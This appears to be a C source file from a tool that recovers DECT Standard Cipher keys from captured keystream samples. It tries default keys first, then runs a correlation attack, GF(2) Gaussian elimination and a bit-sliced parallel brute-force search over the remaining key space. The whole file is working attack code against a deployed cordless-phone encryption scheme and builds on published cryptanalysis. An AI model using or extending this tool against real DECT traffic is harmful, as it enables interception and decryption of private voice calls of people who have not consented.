#include "dsc_solver.h"
#include <stdlib.h>
#include <string.h>
#include <math.h>
#ifdef _OPENMP
#include <omp.h>
#endif

#define R1_LEN 17
#define R2_LEN 19
#define R3_LEN 21
#define R4_LEN 23
#define R1_MASK 0x010020u
#define R2_MASK 0x04100Cu
#define R3_MASK 0x100002u
#define R4_MASK 0x400100u

#define KEY_BITS       64
#define STATE_VARS     108
#define NUM_WIN        35   /* Clock window size per register: [102..136] or [204..238] */
#define MAX_EVAL_BITS  19   /* First 19 keystream bits carry useful correlation */
#define TARGET_RANK    30   /* 30 linear equations -> max 2^34 remaining keys */

static inline uint32_t clock_lfsr(uint32_t r, uint32_t mask) {
    return (r >> 1) ^ ((uint32_t)(-(int32_t)(r & 1u)) & mask);
}

static inline uint32_t combine_fn(uint32_t s6, uint32_t c) {
    uint32_t x10 = (s6 >> 0) & 1u, x11 = (s6 >> 1) & 1u;
    uint32_t x20 = (s6 >> 2) & 1u, x21 = (s6 >> 3) & 1u;
    uint32_t x30 = (s6 >> 4) & 1u, x31 = (s6 >> 5) & 1u;
    return ((x11 & x10 & c) ^ (x20 & x11 & x10) ^ (x21 & x10 & c) ^ (x21 & x20 & x10) ^
            (x30 & x10 & c) ^ (x30 & x20 & x10) ^ (x11 & c) ^ (x11 & x10) ^ (x20 & x11) ^
            (x30 & c) ^ (x31 & c) ^ (x31 & x10) ^ x21 ^ x31);
}

/* Precomputed linear maps: key[0..63] -> state bit at clock t */
static uint64_t g_key_map[3][260][2]; /* [reg][clock][bit0..1] -> 64-bit key mask */
static bool     g_maps_ready = false;

static void init_key_maps(void) {
    if (g_maps_ready) return;
    memset(g_key_map, 0, sizeof(g_key_map));

    const uint32_t masks[3] = { R1_MASK, R2_MASK, R3_MASK };
    const int      lens[3]  = { R1_LEN, R2_LEN, R3_LEN };

    for (int kb = 0; kb < KEY_BITS; kb++) {
        for (int reg = 0; reg < 3; reg++) {
            uint32_t r = 0;
            for (int i = 0; i < 64; i++) {
                r = clock_lfsr(r, masks[reg]);
                if (i == kb) r ^= (1u << (lens[reg] - 1));
            }
            for (int t = 0; t < 260; t++) {
                if (r & 1u) g_key_map[reg][t][0] |= (1ULL << kb);
                if (r & 2u) g_key_map[reg][t][1] |= (1ULL << kb);
                r = clock_lfsr(r, masks[reg]);
            }
        }
    }
    g_maps_ready = true;
}

static void compute_iv_states(uint64_t iv, int min_clk, int max_clk,
                              uint8_t iv_s6[3][NUM_WIN]) {
    const uint32_t masks[3] = { R1_MASK, R2_MASK, R3_MASK };
    const int      lens[3]  = { R1_LEN, R2_LEN, R3_LEN };
    iv &= 0x7FFFFFFFFULL;

    for (int reg = 0; reg < 3; reg++) {
        uint32_t r = 0;
        for (int i = 0; i < 64; i++) {
            uint32_t bit = (uint32_t)((iv >> i) & 1ULL);
            r = clock_lfsr(r, masks[reg]) ^ (bit << (lens[reg] - 1));
        }
        /* Advance past 64 key-loading zeros */
        for (int i = 0; i < 64; i++) r = clock_lfsr(r, masks[reg]);
        for (int t = 0; t <= max_clk; t++) {
            if (t >= min_clk) {
                iv_s6[reg][t - min_clk] = (uint8_t)(r & 3u);
            }
            r = clock_lfsr(r, masks[reg]);
        }
    }
}

/* Gaussian elimination over GF(2) */
static int add_equation_gf2(uint64_t pivot_row[KEY_BITS], uint8_t pivot_rhs[KEY_BITS],
                            uint64_t eq_mask, uint8_t eq_rhs) {
    for (int col = 0; col < KEY_BITS; col++) {
        if ((eq_mask >> col) & 1ULL) {
            if (pivot_row[col] != 0ULL) {
                eq_mask ^= pivot_row[col];
                eq_rhs  ^= pivot_rhs[col];
            } else {
                pivot_row[col] = eq_mask;
                pivot_rhs[col] = eq_rhs;
                return 1; /* Rank increased */
            }
        }
    }
    return 0; /* Redundant or contradictory */
}

/* ── 64-bit Bit-Slicing LFSR primitives ───────────────────────────────────── */

static inline void bs_clock_r1(uint64_t r[R1_LEN], uint64_t in_bit) {
    uint64_t fb = r[0];
    for (int b = 0; b < R1_LEN - 1; b++) r[b] = r[b + 1];
    r[5]  ^= fb;
    r[16]  = fb ^ in_bit;
}

static inline void bs_clock_r2(uint64_t r[R2_LEN], uint64_t in_bit) {
    uint64_t fb = r[0];
    for (int b = 0; b < R2_LEN - 1; b++) r[b] = r[b + 1];
    r[2]  ^= fb;
    r[3]  ^= fb;
    r[12] ^= fb;
    r[18]  = fb ^ in_bit;
}

static inline void bs_clock_r3(uint64_t r[R3_LEN], uint64_t in_bit) {
    uint64_t fb = r[0];
    for (int b = 0; b < R3_LEN - 1; b++) r[b] = r[b + 1];
    r[1]  ^= fb;
    r[20]  = fb ^ in_bit;
}

static inline void bs_clock_r4(uint64_t r[R4_LEN], uint64_t in_bit) {
    uint64_t fb = r[0];
    for (int b = 0; b < R4_LEN - 1; b++) r[b] = r[b + 1];
    r[8]  ^= fb;
    r[22]  = fb ^ in_bit;
}

#define BS_CLOCK_IRREG(LEN, FN, r, clk_mask) do { \
    FN((r), 0ULL);                                \
    FN((r), 0ULL);                                \
    uint64_t s3[LEN];                             \
    memcpy(s3, (r), sizeof(s3));                  \
    FN(s3, 0ULL);                                 \
    for (int _b = 0; _b < (LEN); _b++) {          \
        (r)[_b] = ((clk_mask) & s3[_b]) ^ (~(clk_mask) & (r)[_b]); \
    }                                             \
} while (0)

static inline uint64_t bs_combine(uint64_t c,
                                  const uint64_t r1[R1_LEN],
                                  const uint64_t r2[R2_LEN],
                                  const uint64_t r3[R3_LEN]) {
    uint64_t x10 = r1[0], x11 = r1[1];
    uint64_t x20 = r2[0], x21 = r2[1];
    uint64_t x30 = r3[0], x31 = r3[1];

    return ((x11 & x10 & c) ^ (x20 & x11 & x10) ^ (x21 & x10 & c) ^ (x21 & x20 & x10) ^
            (x30 & x10 & c) ^ (x30 & x20 & x10) ^ (x11 & c) ^ (x11 & x10) ^ (x20 & x11) ^
            (x30 & c) ^ (x31 & c) ^ (x31 & x10) ^ x21 ^ x31);
}

static bool search_nullspace(const uint64_t pivot_row[KEY_BITS],
                             const uint8_t pivot_rhs[KEY_BITS],
                             const int free_cols[KEY_BITS],
                             int num_free,
                             const dsc_ks_sample_t *verify_samples,
                             size_t verify_count,
                             uint8_t ck_out[DSC_KEY_BYTES]) {
    if (verify_count == 0) return false;

    size_t seg_off0 = (verify_samples[0].dir == DSC_DIR_PP_TO_FP) ? DSC_SEG_BYTES : 0u;
    size_t ks_off0  = (verify_samples[0].type == DSC_SAMPLE_B_SILENCE)
                      ? (seg_off0 + DSC_AFIELD_TAIL_BYTES)
                      : seg_off0;
    size_t target_bit_start = ks_off0 * 8u;
    uint8_t target_byte     = verify_samples[0].keystream[0];

    /* Precompute IV state after 64 clocks for verify_samples[0] */
    uint32_t iv_r1 = 0, iv_r2 = 0, iv_r3 = 0, iv_r4 = 0;
    uint64_t iv0 = verify_samples[0].iv & 0x7FFFFFFFFULL;
    for (int i = 0; i < 64; i++) {
        uint32_t kb = (uint32_t)((iv0 >> i) & 1ULL);
        iv_r1 = clock_lfsr(iv_r1, R1_MASK) ^ (kb << (R1_LEN - 1));
        iv_r2 = clock_lfsr(iv_r2, R2_MASK) ^ (kb << (R2_LEN - 1));
        iv_r3 = clock_lfsr(iv_r3, R3_MASK) ^ (kb << (R3_LEN - 1));
        iv_r4 = clock_lfsr(iv_r4, R4_MASK) ^ (kb << (R4_LEN - 1));
    }

    static const uint64_t lane_pat[6] = {
        0xAAAAAAAAAAAAAAAAULL, 0xCCCCCCCCCCCCCCCCULL, 0xF0F0F0F0F0F0F0F0ULL,
        0xFF00FF00FF00FF00ULL, 0xFFFF0000FFFF0000ULL, 0xFFFFFFFF00000000ULL
    };

    int low_free  = (num_free < 6) ? num_free : 6;
    int high_free = num_free - low_free;
    uint64_t outer_iters = 1ULL << high_free;
    uint64_t active_lanes_mask = (low_free == 6) ? ~0ULL : ((1ULL << (1u << low_free)) - 1ULL);

    volatile int found = 0;

    #pragma omp parallel for schedule(dynamic, 64)
    for (uint64_t idx = 0; idx < outer_iters; idx++) {
        int local_found = 0;
        #pragma omp atomic read
        local_found = found;
        if (local_found) continue;

        uint64_t key_slice[KEY_BITS];
        memset(key_slice, 0, sizeof(key_slice));

        for (int d = 0; d < low_free; d++) {
            key_slice[free_cols[d]] = lane_pat[d];
        }
        for (int d = 0; d < high_free; d++) {
            key_slice[free_cols[low_free + d]] = ((idx >> d) & 1ULL) ? ~0ULL : 0ULL;
        }
        for (int col = KEY_BITS - 1; col >= 0; col--) {
            if (pivot_row[col] != 0ULL) {
                uint64_t acc  = pivot_rhs[col] ? ~0ULL : 0ULL;
                uint64_t rest = pivot_row[col] & ~(1ULL << col);
                while (rest) {
                    int c = __builtin_ctzll(rest);
                    acc  ^= key_slice[c];
                    rest &= rest - 1;
                }
                key_slice[col] = acc;
            }
        }

        uint64_t r1[R1_LEN], r2[R2_LEN], r3[R3_LEN], r4[R4_LEN];
        for (int b = 0; b < R1_LEN; b++) r1[b] = ((iv_r1 >> b) & 1u) ? ~0ULL : 0ULL;
        for (int b = 0; b < R2_LEN; b++) r2[b] = ((iv_r2 >> b) & 1u) ? ~0ULL : 0ULL;
        for (int b = 0; b < R3_LEN; b++) r3[b] = ((iv_r3 >> b) & 1u) ? ~0ULL : 0ULL;
        for (int b = 0; b < R4_LEN; b++) r4[b] = ((iv_r4 >> b) & 1u) ? ~0ULL : 0ULL;

        for (int k = 0; k < KEY_BITS; k++) {
            uint64_t kb = key_slice[k];
            bs_clock_r1(r1, kb);
            bs_clock_r2(r2, kb);
            bs_clock_r3(r3, kb);
            bs_clock_r4(r4, kb);
        }

        uint64_t comb = 0ULL;
        uint64_t mismatch = 0ULL;
        size_t total_rounds = 40u + target_bit_start + 8u;

        for (size_t i = 0; i < total_rounds; i++) {
            if (i == 11u) {
                uint64_t z1 = 0, z2 = 0, z3 = 0, z4 = 0;
                for (int b = 0; b < R1_LEN; b++) z1 |= r1[b];
                for (int b = 0; b < R2_LEN; b++) z2 |= r2[b];
                for (int b = 0; b < R3_LEN; b++) z3 |= r3[b];
                for (int b = 0; b < R4_LEN; b++) z4 |= r4[b];
                r1[R1_LEN - 1] ^= ~z1;
                r2[R2_LEN - 1] ^= ~z2;
                r3[R3_LEN - 1] ^= ~z3;
                r4[R4_LEN - 1] ^= ~z4;
            }

            comb = bs_combine(comb, r1, r2, r3);

            if (i >= 40u + target_bit_start) {
                size_t bit_in_byte = i - (40u + target_bit_start);
                uint64_t exp_mask = ((target_byte >> (7u - bit_in_byte)) & 1u) ? ~0ULL : 0ULL;
                mismatch |= (comb ^ exp_mask);
            }

            if (i + 1u < total_rounds) {
                uint64_t c1 = r2[9] ^ r3[10] ^ r4[0];
                uint64_t c2 = r1[8] ^ r3[10] ^ r4[1];
                uint64_t c3 = r1[8] ^ r2[9]  ^ r4[2];

                BS_CLOCK_IRREG(R1_LEN, bs_clock_r1, r1, c1);
                BS_CLOCK_IRREG(R2_LEN, bs_clock_r2, r2, c2);
                BS_CLOCK_IRREG(R3_LEN, bs_clock_r3, r3, c3);
                bs_clock_r4(r4, 0ULL);
                bs_clock_r4(r4, 0ULL);
                bs_clock_r4(r4, 0ULL);
            }
        }

        uint64_t match_mask = (~mismatch) & active_lanes_mask;
        while (match_mask) {
            int lane = __builtin_ctzll(match_mask);
            match_mask &= match_mask - 1;

            uint8_t ck[DSC_KEY_BYTES];
            memset(ck, 0, sizeof(ck));
            for (int k = 0; k < KEY_BITS; k++) {
                if ((key_slice[k] >> lane) & 1ULL) {
                    ck[k / 8] |= (uint8_t)(1u << (k & 7));
                }
            }

            bool ok = true;
            uint8_t ks[DSC_KEYSTREAM_BYTES];
            for (size_t s = 0; s < verify_count; s++) {
                dsc_keystream(ck, verify_samples[s].iv, ks);
                size_t seg_off = (verify_samples[s].dir == DSC_DIR_PP_TO_FP) ? DSC_SEG_BYTES : 0u;
                size_t ks_off  = (verify_samples[s].type == DSC_SAMPLE_B_SILENCE)
                                 ? (seg_off + DSC_AFIELD_TAIL_BYTES)
                                 : seg_off;
                size_t cmp_len = (verify_samples[s].type == DSC_SAMPLE_B_SILENCE)
                                 ? DSC_BFIELD_BYTES
                                 : DSC_AFIELD_TAIL_BYTES;

                if (memcmp(ks + ks_off, verify_samples[s].keystream, cmp_len) != 0) {
                    ok = false;
                    break;
                }
            }

            if (ok) {
                #pragma omp critical
                {
                    if (!found) {
                        memcpy(ck_out, ck, DSC_KEY_BYTES);
                        found = 1;
                    }
                }
                break;
            }
        }
    }

    return found != 0;
}


bool dsc_solver_verify_key(const uint8_t ck[DSC_KEY_BYTES],
                           const dsc_ks_sample_t *samples,
                           size_t sample_count) {
    if (!ck || !samples || sample_count == 0) return false;
    size_t verify_count = (sample_count < 4) ? sample_count : 4;
    uint8_t ks[DSC_KEYSTREAM_BYTES];

    for (size_t s = 0; s < verify_count; s++) {
        dsc_keystream(ck, samples[s].iv, ks);
        size_t seg_off = (samples[s].dir == DSC_DIR_PP_TO_FP) ? DSC_SEG_BYTES : 0u;
        size_t ks_off  = (samples[s].type == DSC_SAMPLE_B_SILENCE)
                         ? (seg_off + DSC_AFIELD_TAIL_BYTES)
                         : seg_off;
        size_t cmp_len = (samples[s].type == DSC_SAMPLE_B_SILENCE)
                         ? DSC_BFIELD_BYTES
                         : DSC_AFIELD_TAIL_BYTES;
        if (memcmp(ks + ks_off, samples[s].keystream, cmp_len) != 0) {
            return false;
        }
    }
    return true;
}

bool dsc_solver_try_default_keys(const dsc_ks_sample_t *samples,
                                 size_t sample_count,
                                 uint8_t ck_out[DSC_KEY_BYTES],
                                 const char **name_out) {
    if (!samples || sample_count == 0 || !ck_out) return false;

    static const struct {
        const char *name;
        uint8_t ck[DSC_KEY_BYTES];
    } presets[] = {
        { "all-zero",         {0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00} },
        { "all-ff",           {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF} },
        { "0123456789ABCDEF", {0x01,0x23,0x45,0x67,0x89,0xAB,0xCD,0xEF} },
        { "0001020304050607", {0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07} },
        { "all-AA",           {0xAA,0xAA,0xAA,0xAA,0xAA,0xAA,0xAA,0xAA} },
        { "all-55",           {0x55,0x55,0x55,0x55,0x55,0x55,0x55,0x55} },
        { "all-11",           {0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11} },
        { "ascii-00000000",   {'0','0','0','0','0','0','0','0'} },
        { "ascii-12345678",   {'1','2','3','4','5','6','7','8'} },
    };

    for (size_t i = 0; i < sizeof(presets) / sizeof(presets[0]); i++) {
        if (dsc_solver_verify_key(presets[i].ck, samples, sample_count)) {
            memcpy(ck_out, presets[i].ck, DSC_KEY_BYTES);
            if (name_out) *name_out = presets[i].name;
            return true;
        }
    }
    return false;
}

bool dsc_solver_recover_key(const dsc_ks_sample_t *samples,
                            size_t sample_count,
                            uint8_t ck_out[DSC_KEY_BYTES]) {
    if (!samples || sample_count == 0 || !ck_out) return false;
    if (dsc_solver_try_default_keys(samples, sample_count, ck_out, NULL)) {
        return true;
    }
    init_key_maps();

    bool is_b_silence = (samples[0].type == DSC_SAMPLE_B_SILENCE);
    int  min_clk = is_b_silence ? 204 : 102;
    int  max_clk = min_clk + NUM_WIN - 1;
    size_t bit_offset = is_b_silence ? (DSC_AFIELD_TAIL_BYTES * 8u) : 0u;

    /* 42,875 clock combinations x 64 possible 6-bit combiner states */
    const size_t NUM_COMBS = (size_t)NUM_WIN * NUM_WIN * NUM_WIN;
    float *scores = (float *)calloc(NUM_COMBS * 64u, sizeof(float));
    if (!scores) return false;

    for (size_t s = 0; s < sample_count; s++) {
        uint8_t iv_s6[3][NUM_WIN];
        compute_iv_states(samples[s].iv, min_clk, max_clk, iv_s6);

        int eval_bits = (samples[s].type == DSC_SAMPLE_C_CHANNEL) ? MAX_EVAL_BITS : 16;
        uint8_t prev_bit = 0;
        for (int b = 0; b < eval_bits; b++) {
            uint8_t z = (samples[s].keystream[b / 8] >> (7 - (b & 7))) & 1u;
            if (b > 0) {
                float llr = 0.05f; /* Positive log-likelihood increment for matching combiner */
                for (int i = 0; i < NUM_WIN; i++) {
                    for (int j = 0; j < NUM_WIN; j++) {
                        for (int k = 0; k < NUM_WIN; k++) {
                            size_t comb_idx = ((size_t)i * NUM_WIN + (size_t)j) * NUM_WIN + (size_t)k;
                            uint8_t iv6 = (uint8_t)(iv_s6[0][i] | (iv_s6[1][j] << 2) | (iv_s6[2][k] << 4));
                            for (uint32_t k6 = 0; k6 < 64; k6++) {
                                if (combine_fn(k6 ^ iv6, prev_bit) == z) {
                                    scores[comb_idx * 64u + k6] += llr;
                                }
                            }
                        }
                    }
                }
            }
            prev_bit = z;
        }
        (void)bit_offset;
    }

    /* Collapse top entries into weighted votes on 108 state variables */
    double var_vote0[STATE_VARS];
    double var_vote1[STATE_VARS];
    memset(var_vote0, 0, sizeof(var_vote0));
    memset(var_vote1, 0, sizeof(var_vote1));

    for (size_t c = 0; c < NUM_COMBS; c++) {
        int i = (int)(c / (NUM_WIN * NUM_WIN));
        int j = (int)((c / NUM_WIN) % NUM_WIN);
        int k = (int)(c % NUM_WIN);

        float best = -1e9f;
        uint32_t best_k6 = 0;
        for (uint32_t k6 = 0; k6 < 64; k6++) {
            float sc = scores[c * 64u + k6];
            if (sc > best) { best = sc; best_k6 = k6; }
        }
        double w = (best > 0.0f) ? (double)best : 0.0;
        int vars[6] = { i, i + 1, 36 + j, 36 + j + 1, 72 + k, 72 + k + 1 };
        for (int v = 0; v < 6; v++) {
            int idx = vars[v];
            if (idx < STATE_VARS) {
                if ((best_k6 >> v) & 1u) var_vote1[idx] += w;
                else                     var_vote0[idx] += w;
            }
        }
    }
    free(scores);

    /* Sort 108 variables by confidence */
    typedef struct { int var_idx; double conf; uint8_t bit; } var_rank_t;
    var_rank_t ranked[STATE_VARS];
    for (int v = 0; v < STATE_VARS; v++) {
        ranked[v].var_idx = v;
        if (var_vote1[v] >= var_vote0[v]) {
            ranked[v].bit  = 1;
            ranked[v].conf = var_vote1[v] - var_vote0[v];
        } else {
            ranked[v].bit  = 0;
            ranked[v].conf = var_vote0[v] - var_vote1[v];
        }
    }
    for (int a = 0; a < STATE_VARS - 1; a++) {
        for (int b = a + 1; b < STATE_VARS; b++) {
            if (ranked[b].conf > ranked[a].conf) {
                var_rank_t tmp = ranked[a];
                ranked[a] = ranked[b];
                ranked[b] = tmp;
            }
        }
    }

    /* Key-Ranking (thesis-webview.pdf Sec. 7.6):
     * Collect up to 34 linearly independent equations sorted by |s_x| confidence.
     * Search 2^30 nullspace first, then flip up to 8 weakest RHS bits (1-bit flips)
     * before falling back to the 30-equation (2^34) NTW search. */
    uint64_t sel_mask[34];
    uint8_t  sel_rhs[34];
    int      sel_count = 0;

    uint64_t pivot_row[KEY_BITS];
    uint8_t  pivot_rhs[KEY_BITS];
    memset(pivot_row, 0, sizeof(pivot_row));
    memset(pivot_rhs, 0, sizeof(pivot_rhs));

    for (int v = 0; v < STATE_VARS && sel_count < 34; v++) {
        int var_idx = ranked[v].var_idx;
        int reg = var_idx / 36;
        int off = var_idx % 36;
        if (reg >= 3 || off >= 36) continue;
        int clk = min_clk + off;
        uint64_t eq_mask = g_key_map[reg][clk][0];
        if (add_equation_gf2(pivot_row, pivot_rhs, eq_mask, ranked[v].bit)) {
            sel_mask[sel_count] = eq_mask;
            sel_rhs[sel_count]  = ranked[v].bit;
            sel_count++;
        }
    }

    size_t verify_count = (sample_count < 4) ? sample_count : 4;
    int free_cols[KEY_BITS];
    int num_free = 0;

    if (sel_count >= 34) {
        /* Try ranked 34-equation system (2^30) + 1-bit flips of weakest 8 equations */
        int max_flips = (sel_count > 8) ? 8 : sel_count;
        for (int flip = -1; flip < max_flips; flip++) {
            memset(pivot_row, 0, sizeof(pivot_row));
            memset(pivot_rhs, 0, sizeof(pivot_rhs));
            for (int e = 0; e < sel_count; e++) {
                uint8_t rhs = sel_rhs[e];
                if (flip >= 0 && e == (sel_count - 1 - flip)) rhs ^= 1u;
                add_equation_gf2(pivot_row, pivot_rhs, sel_mask[e], rhs);
            }
            num_free = 0;
            for (int col = 0; col < KEY_BITS; col++) {
                if (pivot_row[col] == 0ULL) free_cols[num_free++] = col;
            }
            if (search_nullspace(pivot_row, pivot_rhs, free_cols, num_free,
                                 samples, verify_count, ck_out)) {
                return true;
            }
        }
    }

    /* Fallback: classic TARGET_RANK (30) equations -> 2^34 nullspace */
    int base_n = (sel_count < TARGET_RANK) ? sel_count : TARGET_RANK;
    memset(pivot_row, 0, sizeof(pivot_row));
    memset(pivot_rhs, 0, sizeof(pivot_rhs));
    for (int e = 0; e < base_n; e++) {
        add_equation_gf2(pivot_row, pivot_rhs, sel_mask[e], sel_rhs[e]);
    }
    num_free = 0;
    for (int col = 0; col < KEY_BITS; col++) {
        if (pivot_row[col] == 0ULL) free_cols[num_free++] = col;
    }
    return search_nullspace(pivot_row, pivot_rhs, free_cols, num_free,
                            samples, verify_count, ck_out);
}

size_t dsc_solver_load_samples(const char *ks_path,
                               dsc_ks_sample_t **out_samples) {
    if (!ks_path || !out_samples) return 0;
    *out_samples = NULL;
    FILE *fp = fopen(ks_path, "rb");
    if (!fp) return 0;

    fseek(fp, 0, SEEK_END);
    long fsz = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    if (fsz <= 0) { fclose(fp); return 0; }

    size_t count = (size_t)fsz / sizeof(dsc_ks_sample_t);
    if (count == 0) { fclose(fp); return 0; }

    dsc_ks_sample_t *buf = (dsc_ks_sample_t *)malloc(count * sizeof(dsc_ks_sample_t));
    if (!buf) { fclose(fp); return 0; }

    size_t rd = fread(buf, sizeof(dsc_ks_sample_t), count, fp);
    fclose(fp);
    *out_samples = buf;
    return rd;
}
